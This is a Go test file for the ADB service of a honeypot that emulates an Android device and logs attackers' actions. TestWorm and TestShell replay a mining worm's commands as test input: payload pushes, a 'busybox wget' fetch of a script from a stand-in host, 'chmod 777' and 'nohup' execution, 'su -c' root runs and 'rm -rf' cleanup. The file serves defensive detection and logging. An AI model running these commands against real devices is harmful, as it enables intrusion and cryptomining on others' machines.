package adb

import (
	"archive/zip"
	"bytes"
	"context"
	"encoding/binary"
	"io"
	"net"
	"net/netip"
	"path"
	"slices"
	"strings"
	"testing"
	"time"

	_ "github.com/the-it-dept/honeypot/internal/cmds/core"
	_ "github.com/the-it-dept/honeypot/internal/cmds/sys"
	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/services/ssh/capture"
	"github.com/the-it-dept/honeypot/internal/shell"
	"github.com/the-it-dept/honeypot/internal/svc"
	"github.com/the-it-dept/honeypot/internal/testkit"
)

type client struct {
	net.Conn
	t    *testing.T
	log  *event.Memory
	end  func()
	next uint32
}

func start(t *testing.T) *client {
	t.Helper()
	d, _, stop := testkit.Deps()
	t.Cleanup(stop)
	s, err := New(d)
	if err != nil {
		t.Fatal(err)
	}
	return dial(t, s.(svc.Service))
}

func dial(t *testing.T, s svc.Service) *client {
	t.Helper()
	c, log, wait := svc.ServeTest(s, "adb")
	_ = c.SetDeadline(time.Now().Add(20 * time.Second))
	return &client{Conn: c, t: t, log: log, end: func() { _ = c.Close(); wait() }}
}

func (c *client) put(cmd, a, b uint32, data string) {
	c.t.Helper()
	if _, err := c.Write(message{cmd, a, b, []byte(data)}.bytes()); err != nil {
		c.t.Fatal(err)
	}
}

func (c *client) get() message {
	c.t.Helper()
	m, _, err := readMessage(c)
	if err != nil {
		c.t.Fatal(err)
	}
	return m
}

func (c *client) connect() {
	c.t.Helper()
	c.put(cnxn, 0x01000001, 256<<10, "host::features=shell_v2,cmd\x00")
	if m := c.get(); m.cmd != cnxn || m.arg1 != 4096 || !strings.HasPrefix(string(m.data), "device::ro.product.name=p281;ro.product.model=") {
		c.t.Fatalf("%+v", m)
	}
}

// ask opens a service, sends it input and returns what it says until it closes. ok is false if it was refused.
func (c *client) ask(name string, input ...string) (out string, ok bool) {
	c.t.Helper()
	c.next++
	me := c.next
	c.put(open, me, 0, name+"\x00")
	m := c.get()
	if m.cmd == clse {
		return "", false
	}
	if m.cmd != okay || m.arg1 != me {
		c.t.Fatalf("%+v", m)
	}
	peer := m.arg0
	send := func() {
		if len(input) > 0 {
			c.put(wrte, me, peer, input[0])
			input = input[1:]
		}
	}
	send()
	for {
		switch m := c.get(); m.cmd {
		case okay:
			send()
		case wrte:
			out += string(m.data)
			c.put(okay, me, peer, "")
		case clse:
			return out, true
		}
	}
}

func TestShell(t *testing.T) {
	c := start(t)
	c.connect()
	for cmd, want := range map[string]string{
		"id":                          "uid=2000(shell) gid=2000(shell)",
		"getprop | grep abi]":         "[ro.product.cpu.abi]: [armeabi-v7a]\n",
		"pm path com.android.shell":   "package:/system/priv-app/Shell/Shell.apk\n",
		"uname -m":                    "armv7l\n",
		"cd /data/local/tmp && pwd":   "/data/local/tmp\n",
		"nosuchthing":                 "/system/bin/sh: nosuchthing: not found\n",
		"su -c id":                    "uid=0(root)",
		"cat /system/build.prop":      "ro.build.version.release=7.1.2\n",
		"ls /sdcard":                  "Download",
		"am start -n com.x/.MainActy": "Starting: Intent { cmp=com.x/.MainActy }\n",
	} {
		if got, ok := c.ask("shell:" + cmd); !ok || !strings.Contains(got, want) {
			t.Errorf("%s: %q", cmd, got)
		}
	}
	// A worm asks whether it, or a rival, is here already.
	for _, cmd := range []string{"pm path com.ufo.miner", "ps | grep com.ufo.miner", "ps | grep trinity"} {
		if got, ok := c.ask("shell:" + cmd); !ok || got != "" {
			t.Errorf("%s: %q", cmd, got)
		}
	}
	if got, _ := c.ask("shell,v2,raw:echo out; echo err >&2; exit 5"); !strings.Contains(got, "\x01\x04\x00\x00\x00out\n") || !strings.Contains(got, "\x02\x04\x00\x00\x00err\n") || !strings.HasSuffix(got, "\x03\x01\x00\x00\x00\x05") {
		t.Errorf("%q", got)
	}
	if got, _ := c.ask("shell,v2,raw:cat", "\x00\x03\x00\x00\x00abc", "\x04\x00\x00\x00\x00"); !strings.HasPrefix(got, "\x01\x03\x00\x00\x00abc") {
		t.Errorf("%q", got)
	}
	if got, _ := c.ask("shell:", "echo typed\r", "exit\r"); !strings.Contains(got, "p281:/ $ ") || !strings.Contains(got, "typed\r\n") {
		t.Errorf("%q", got)
	}
	if _, ok := c.ask("tcp:4444"); ok {
		t.Error("a tunnel opened")
	}
	c.end()
	l := c.log.Events(event.Command)
	if !slices.ContainsFunc(l, func(e event.Event) bool { return e.Command == "pm path com.ufo.miner" }) || slices.ContainsFunc(l, func(e event.Event) bool { return strings.Contains(e.Command, "getprop() {") }) {
		t.Errorf("%+v", l)
	}
	if len(c.log.Events(event.Forward)) != 1 || c.log.Events(Connect)[0].Client != "host::features=shell_v2,cmd" {
		t.Error("the tunnel or the client's name is missing")
	}
	if p := c.log.Events(event.Internal); len(p) > 0 {
		t.Errorf("%+v", p)
	}
}

func item(id string, n int, data string) string {
	return id + string(binary.LittleEndian.AppendUint32(nil, uint32(n))) + data
}

func TestPush(t *testing.T) {
	c := start(t)
	c.connect()
	body := strings.Repeat("dex\n035", 9000) + string(apk(t, "com.example.miner")) // what comes before a zip does not hurt it
	all := item("SEND", 29, "/data/local/tmp/ufo.apk,33261") + item("DATA", 60_000, body[:60_000]) + item("DATA", len(body)-60_000, body[60_000:]) + item("DONE", 1700000000, "") + item("STAT", 23, "/data/local/tmp/ufo.apk") + item("RECV", 5, "/nope") + item("QUIT", 0, "")
	var parts []string
	for p := range slices.Chunk([]byte(all), 4096) {
		parts = append(parts, string(p))
	}
	got, ok := c.ask("sync:", parts...)
	want := item("OKAY", 0, "") + "STAT" + string([]byte{0xed, 0x81, 0, 0})
	if !ok || !strings.HasPrefix(got, want) || !strings.HasSuffix(got, "FAIL\x19\x00\x00\x00No such file or directory") {
		t.Errorf("%q", got)
	}
	if got, _ := c.ask("shell:pm path com.example.miner"); got != "" {
		t.Errorf("%q before it is installed", got)
	}
	if got, _ := c.ask("shell:ls -l /data/local/tmp; pm install /data/local/tmp/ufo.apk"); !strings.Contains(got, "ufo.apk") || !strings.HasSuffix(got, "Success\n") {
		t.Errorf("%q", got)
	}
	if got, _ := c.ask("shell:pm path com.example.miner; am start -n com.example.miner/.Main; pm list packages -3"); got != "package:/data/app/com.example.miner-1/base.apk\nStarting: Intent { cmp=com.example.miner/.Main }\npackage:com.example.miner\n" {
		t.Errorf("%q", got)
	}
	c.end()
	if l := c.log.Events(event.FileUpload); len(l) < 1 || l[0].File != "/data/local/tmp/ufo.apk" || l[0].Size != int64(len(body)) {
		t.Errorf("%+v", l)
	}
}

// apk is a package with a binary manifest, as aapt writes it.
func apk(t testing.TB, name string) []byte {
	t.Helper()
	le := binary.LittleEndian
	texts := []string{"package", "android.permission.INTERNET", name + ".Main", name}
	var data, offs []byte
	for _, s := range texts {
		offs = le.AppendUint32(offs, uint32(len(data)))
		data = le.AppendUint16(data, uint16(len(s)))
		for _, c := range []byte(s) {
			data = append(data, c, 0)
		}
		data = append(data, 0, 0)
	}
	m := []byte{3, 0, 8, 0, 0, 0, 0, 0, 1, 0, 28, 0, 0, 0, 0, 0}
	for _, v := range []uint32{uint32(len(texts)), 0, 0, uint32(28 + len(offs)), 0} {
		m = le.AppendUint32(m, v)
	}
	m = append(append(m, offs...), data...)
	var b bytes.Buffer
	z := zip.NewWriter(&b)
	w, err := z.Create("AndroidManifest.xml")
	if err != nil {
		t.Fatal(err)
	}
	_, _ = w.Write(m)
	_ = z.Close()
	return b.Bytes()
}

func FuzzPackageName(f *testing.F) {
	f.Add(apk(f, "com.example.miner"), []byte{3, 0, 8, 0, 0, 0, 0, 0, 1, 0, 28, 0})
	f.Fuzz(func(t *testing.T, file, manifest []byte) {
		if n := packageName(file); len(n) > 128 {
			t.Error(n)
		}
		if l := manifestStrings(manifest); len(l) > 4096 {
			t.Error("more strings than it takes")
		}
	})
}

// The box says nothing of the server beside it, whatever is asked of it.
func TestDeviceOfItsOwn(t *testing.T) {
	d, _, stop := testkit.Deps()
	defer stop()
	v := newAndroid(d.Machine)
	host, m := d.Machine, d.Machine
	d = v.Deps(d)
	bad := []string{host.Hostname, host.PrivateIP.String(), host.MAC, "md0", "nvidia", "NVIDIA", "eno1", "eno3", "x86_64", "Ubuntu", "ubuntu", "shared libraries", "/raid", m.Versions.Kernel}
	ask := func(cmd string) string {
		sess := svc.NewSession(d.Bus, "adb", netip.MustParseAddrPort("198.51.100.7:4000"), 5555)
		var out bytes.Buffer
		ctx, cancel := context.WithTimeout(t.Context(), 300*time.Millisecond)
		defer cancel()
		v.New(shell.Options{Deps: d, Sess: sess, Stdin: strings.NewReader(""), Stdout: &out, Stderr: &out, Env: map[string]string{}}).Run(ctx, cmd)
		said := strings.ReplaceAll(out.String(), cmd, "")
		for _, w := range bad {
			if i := strings.Index(said, w); i >= 0 {
				t.Errorf("%s: says %q: %.300q", cmd, w, said[max(0, i-100):])
			}
		}
		return out.String()
	}
	has := map[string]bool{"sh": true}
	for _, p := range v.Programs() {
		has[path.Base(p)] = true
		ask(p)
		ask(path.Base(p) + " --help")
	}
	for a := range strings.FieldsSeq(v.Applets) {
		ask("busybox " + a)
	}
	for _, n := range shell.Names() {
		got := ask(n)
		if e, _ := shell.Lookup(n); !has[n] && !e.Builtin && got != "/system/bin/sh: "+n+": not found\n" {
			t.Errorf("%s: %.200q", n, got)
		}
	}
	for _, x := range [][2]string{
		{"df -h", "/dev/block/data"},
		{"df", "Filesystem"},
		{"ip addr", "inet 192.168.1."},
		{"ip route", "192.168.1.0/24 dev eth0"},
		{"free -m", "Mem:             1768"},
		{"mount", "/dev/block/system on /system type ext4 (ro,seclabel"},
		{"netstat -an", "0.0.0.0:5555"},
		{"cat /proc/meminfo", "1810468 kB"},
		{"getenforce", "Permissive\n"},
		{"uptime", "0 users,  load average: 4.12, 4.07, 4.01\n"},
		{"ps", "/sbin/adbd\n"},
		{"su 0 id -u", "0\n"},
		{"su root sh -c 'id; pwd'", "uid=0(root)"},
		{"setprop a.b c; getprop a.b", "c\n"},
		{"getprop a.b", "c\n"},
		{"settings put global x 5", ""},
		{"settings get global x", "5\n"},
		{"toybox id", "uid=2000"},
		{"busybox nosuch", "nosuch: applet not found\n"},
		{"cat /proc/mounts | wc -l", "8\n"},
		{"screencap -p | head -c 4 | od", "050211"},
		{"nohup echo hi", "hi\n"},
		{"cp /system/bin/toybox /data/local/tmp/t; /data/local/tmp/t; rm /data/local/tmp/t", "getprop\n"},
	} {
		if got := ask(x[0]); !strings.Contains(got, x[1]) {
			t.Errorf("%s: %q, want %q", x[0], got, x[1])
		}
	}
}

// What a miner's worm does on 5555: look for itself, push, install, start, and fetch the rest with what the box has.
func TestWorm(t *testing.T) {
	c := start(t)
	c.connect()
	bot := "\x7fELF\x01\x01\x01" + strings.Repeat("\x00", 9) + "\x02\x00\x28\x00" + strings.Repeat("trinity!", 100)
	if _, ok := c.ask("sync:", item("SEND", 29, "/data/local/tmp/trinity,33261")+item("DATA", len(bot), bot)+item("DONE", 1700000000, "")+item("QUIT", 0, "")); !ok {
		t.Fatal("no sync")
	}
	for _, x := range [][2]string{
		{"ps | grep trinity", ""},
		{"cd /data/local/tmp; busybox wget http://198.51.100.99/w.sh; echo at $?", "Connecting to 198.51.100.99"},
		{"cd /data/local/tmp; chmod 777 trinity; nohup /data/local/tmp/trinity -t 4", ""},
		{"su -c /data/local/tmp/trinity", ""},
		{"rm -rf /data/local/tmp/*; ls /data/local/tmp", ""},
	} {
		if got, ok := c.ask("shell:" + x[0]); !ok || !strings.HasPrefix(got, x[1]) || strings.Contains(got, "shared libraries") || strings.Contains(got, "cannot execute") {
			t.Errorf("%s: %q", x[0], got)
		}
	}
	c.end()
	if l := c.log.Events(event.Download); len(l) != 1 || l[0].URL != "http://198.51.100.99/w.sh" {
		t.Errorf("downloads: %+v", l)
	}
	if l := c.log.Events(shell.MalwareRun); len(l) != 2 || l[0].Size != int64(len(bot)) || l[0].Data["arch"] != "arm" {
		t.Errorf("runs: %+v", l)
	}
}

// adb root takes effect on the next connection, and stays.
func TestRoot(t *testing.T) {
	d, _, stop := testkit.Deps()
	t.Cleanup(stop)
	x, err := New(d)
	if err != nil {
		t.Fatal(err)
	}
	c := dial(t, x.(svc.Service))
	c.connect()
	c.put(open, 1, 0, "root:\x00")
	if m := c.get(); m.cmd != okay {
		t.Fatalf("%+v", m)
	}
	if m := c.get(); string(m.data) != "restarting adbd as root\n" {
		t.Errorf("%q", m.data)
	}
	c.put(okay, 1, 1, "")
	if _, err := io.ReadAll(c); err != nil {
		t.Error(err)
	}
	c.end()
	c = dial(t, x.(svc.Service))
	c.connect()
	if got, _ := c.ask("shell:id"); !strings.HasPrefix(got, "uid=0(root)") {
		t.Errorf("%q", got)
	}
	if got, _ := c.ask("root:"); got != "adbd is already running as root\n" {
		t.Errorf("%q", got)
	}
	c.end()
}

// A push that never finishes is kept as far as it came.
func TestCutPush(t *testing.T) {
	c := start(t)
	c.connect()
	c.put(open, 1, 0, "sync:\x00")
	c.get()
	c.put(wrte, 1, 1, item("SEND", 15, "/data/local/tmp")+item("DATA", 60_000, "half"))
	c.get()
	c.end()
	if l := c.log.Events(event.FileUpload); len(l) != 1 || l[0].Size != 4 {
		t.Errorf("%+v", l)
	}
}

func TestNotADB(t *testing.T) {
	for _, in := range []string{"GET / HTTP/1.1\r\nHost: example.com\r\n\r\n", string(message{open, 1, 0, []byte("shell:id")}.bytes()),
		"CNXN\x00\x00\x00\x01\x00\x10\x00\x00\xff\xff\xff\xff\x00\x00\x00\x00\xbc\xb1\xa7\xb1"} {
		c := start(t)
		_, _ = io.WriteString(c, in)
		if b, _ := io.ReadAll(c); len(b) > 0 {
			t.Errorf("%q was answered with %q", in, b)
		}
		c.end()
		if len(c.log.Events(event.Payload)) != 1 {
			t.Errorf("%q was not recorded", in)
		}
	}
}

func TestManyStreams(t *testing.T) {
	c := start(t)
	c.connect()
	for i := range uint32(100) {
		c.put(open, i+1, 0, "shell:cat\x00")
	}
	opened := 0
	for range 100 {
		if m := c.get(); m.cmd == okay {
			opened++
		}
	}
	if opened != maxStreams {
		t.Errorf("%d streams opened", opened)
	}
	c.end()
}

func FuzzReadMessage(f *testing.F) {
	f.Add(message{open, 1, 0, []byte("shell:id\x00")}.bytes())
	f.Fuzz(func(t *testing.T, b []byte) {
		m, _, err := readMessage(bytes.NewReader(b))
		if err == nil && !bytes.HasPrefix(b[24:], m.data) {
			t.Error("the data is not what was sent")
		}
	})
}

// acker is a client that takes everything at once.
type acker struct{ s *stream }

func (a acker) Write(p []byte) (int, error) {
	if string(p[:4]) == "WRTE" {
		a.s.acked <- struct{}{}
	}
	return len(p), nil
}

// FuzzSync feeds the file copying service, whose client is a reader here.
func FuzzSync(f *testing.F) {
	d, _, stop := testkit.Deps()
	f.Cleanup(stop)
	v := newAndroid(d.Machine)
	d = v.Deps(d)
	f.Add(item("SEND", 8, "/tmp/a,1")+item("DATA", 3, "abc")+item("DONE", 1, ""), false)
	f.Add(item("LIST", 7, "/system")+item("RECV", 18, "/system/build.prop")+item("STAT", 1, "/"), false)
	f.Add("\x00\x03\x00\x00\x00abc\x05\x05\x00\x00\x0024x80", true)
	f.Fuzz(func(t *testing.T, in string, frames bool) {
		sess := svc.NewSession(d.Bus, "adb", netip.MustParseAddrPort("198.51.100.7:4000"), 5555)
		c := &conn{d: d, android: v, sess: sess, w: io.Discard, most: 4096}
		c.user = shell.Account(d, sess.Src.Addr(), v.User)
		c.watch = capture.Start(d, sess)
		s := &stream{c: c, in: make(chan []byte, 1), acked: make(chan struct{}, 1), gone: make(chan struct{}), ctx: t.Context(), have: []byte(in)}
		c.w = acker{s}
		s.hangUp()
		if frames {
			_, _ = io.Copy(io.Discard, &framed{s: s})
			return
		}
		c.sync(t.Context(), s)
	})
}
